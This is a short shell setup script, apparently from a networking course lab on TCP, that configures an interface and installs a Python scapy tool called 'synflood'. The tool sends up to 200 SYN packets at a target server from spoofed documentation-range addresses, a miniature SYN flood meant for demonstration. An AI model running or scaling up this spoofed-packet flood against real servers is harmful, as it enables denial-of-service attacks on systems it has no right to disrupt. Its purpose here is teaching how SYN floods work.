ip link set eth1 mtu 1500
ip addr add 192.168.1.10/24 dev eth1
ip route replace default via 192.168.1.1
# one TCP segment per packet in captures (05-tcp/06 explains offloads)
ethtool -K eth1 tso off gso off gro off >/dev/null 2>&1
# Part 4: a SYN flood in miniature (20 SYNs a second, from addresses nobody owns)
cat > /usr/local/bin/synflood <<'PY'
#!/usr/bin/env python3
"""synflood <server> <port> [count]: send SYNs from made-up addresses 203.0.113.1, .2, ...
20 a second. Nobody owns those addresses, so the server's SYN-ACKs are never answered."""
import sys
from scapy.all import IP, TCP, send
dst, port = sys.argv[1], int(sys.argv[2])
n = min(int(sys.argv[3]) if len(sys.argv) > 3 else 20, 200)
send([IP(src=f"203.0.113.{i}", dst=dst) / TCP(sport=40000 + i, dport=port, flags="S")
      for i in range(1, n + 1)], inter=0.05, verbose=0)
print(f"sent {n} SYNs to {dst}:{port} from 203.0.113.1-{n}")
PY
chmod +x /usr/local/bin/synflood
